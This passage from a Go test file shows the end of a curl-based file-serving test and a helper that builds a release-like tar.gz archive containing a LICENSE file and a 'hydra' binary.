		if (err == nil) != tc.want || (statErr == nil) != tc.want {
			t.Errorf("curl %s: error = %v, file = %v, want served %v\n%s", tc.args, err, statErr, tc.want, out)
		}
	}
}

// hydraArchive returns a release-like tar.gz: hydra beside another file.
func hydraArchive(t *testing.T, binary string) []byte {
	t.Helper()
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	for _, f := range []struct{ name, body string }{{"LICENSE", "license\n"}, {"hydra", binary}} {
		if err := tw.WriteHeader(&tar.Header{Name: f.name, Mode: 0o755, Size: int64(len(f.body))}); err != nil {
			t.Fatal(err)
		}
		if _, err := tw.Write([]byte(f.body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatal(err)
	}
	if err := gz.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}
